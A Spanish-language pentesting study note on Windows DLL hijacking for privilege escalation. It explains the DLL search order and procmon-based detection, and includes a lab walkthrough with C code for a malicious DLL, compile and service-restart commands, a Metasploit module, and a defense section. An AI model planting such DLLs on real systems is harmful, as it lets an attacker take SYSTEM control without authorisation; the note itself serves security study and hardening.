---
tags: [pentest, privesc, windows, dll-hijacking, empresas]
---

# DLL Hijacking

Si un proceso privilegiado (SYSTEM) carga una DLL **sin ruta absoluta** y tú puedes escribir en alguno de los directorios donde Windows la busca, puedes hacer que cargue tu DLL. Solo en **lab / scope autorizado**.

## Orden de búsqueda de DLL (simplificado)

1. Directorio desde el que se lanzó la aplicación
2. `C:\Windows\System32` (`SystemDirectory`)
3. `C:\Windows\System` (16-bit)
4. `C:\Windows` (`WindowsDirectory`)
5. Directorio de trabajo actual (CWD)
6. `PATH` del sistema y del usuario

Si el binario pide `version.dll` o `sqlite3.dll` y no está en `System32`, Windows sigue buscando; un directorio del `PATH` o la carpeta de la app escribible gana.

## Detección

| Comando | Para qué sirve |
|---|---|
| `Get-CimInstance Win32_Service \| Where PathName -match ' ' \| Select Name,PathName` | Encuentra servicios con ruta sin comillas (relacionado) |
| `icacls "C:\Program Files\App"` | Muestra si puedes escribir en la carpeta del servicio |
| `echo %PATH%` / `Get-ChildItem Env:PATH` | Lista directorios del PATH donde podrías colocar la DLL |
| `procmon.exe` (Sysinternals) | **La herramienta clave:** filtrar `Process Name = servicio.exe` + `Result = NAME NOT FOUND` + `Path ends with .dll` para ver exactamente qué DLL busca y dónde |
| `Dependencies` (Dependency Walker moderno) | Árbol de imports/exports de un EXE |

## Explotación (lab)

1. Con `procmon`, identificar `C:\Ruta\App\missing.dll` con resultado `NAME NOT FOUND` en un servicio que corre como SYSTEM.
2. Comprobar permisos: `icacls "C:\Ruta\App"`.
3. Compilar una DLL de prueba (en tu máquina) que al cargarse ejecute `system("...")` y abra una shell con los privilegios del servicio (SYSTEM):

```c
// dll.c — SOLO LABORATORIO: DLL de prueba que lanza cmd.exe
#include <windows.h>
BOOL APIENTRY DllMain(HMODULE h, DWORD reason, LPVOID reserved) {
    if (reason == DLL_PROCESS_ATTACH)
        system("cmd.exe /c C:\\Windows\\Temp\\proof.bat");
    return TRUE;
}
```

```sh
x86_64-w64-mingw32-gcc -shared -o missing.dll dll.c
```

4. Copiar `missing.dll` a la carpeta escribible y reiniciar el servicio:

```bat
copy missing.dll "C:\Ruta\App\missing.dll"
sc stop NombreServicio
sc start NombreServicio
```

5. Verificar `whoami` en la shell obtenida y **borrar la DLL** al terminar.

Metasploit:

```msf
use exploit/windows/local/dll_hijacking
set SESSION <id>
run
```

## Variantes

- **PATH hijacking:** si un servicio llama a `program.exe` sin ruta y un directorio del PATH es writable, colocas ahí tu EXE.
- **Writable `%PATH%` de usuario:** afecta a procesos ejecutados por ese usuario, no a SYSTEM.
- **Phantom DLL hijacking:** DLL que no existe pero el EXE la busca por diseño (`procmon` la detecta).

## Defensa

```powershell
# Quitar escritura de Users/Everyone en carpetas de aplicaciones y servicios
icacls "C:\Program Files\App" /inheritance:r /grant:r "SYSTEM:(OI)(CI)F" "Administrators:(OI)(CI)F"
# Usar rutas absolutas para cargar DLLs (LoadLibrary con ruta completa)
# Configurar SafeDllSearchMode = 1 (por defecto desde XP SP2) y CWDIllegalInDllSearch
# AppLocker / WDAC para bloquear DLLs no firmadas
```

Ver [[08-PRIVESC-WINDOWS/Service Misconfigurations|Service Misconfigurations]] y [[08-PRIVESC-WINDOWS/Unquoted Service Paths|Unquoted Service Paths]].
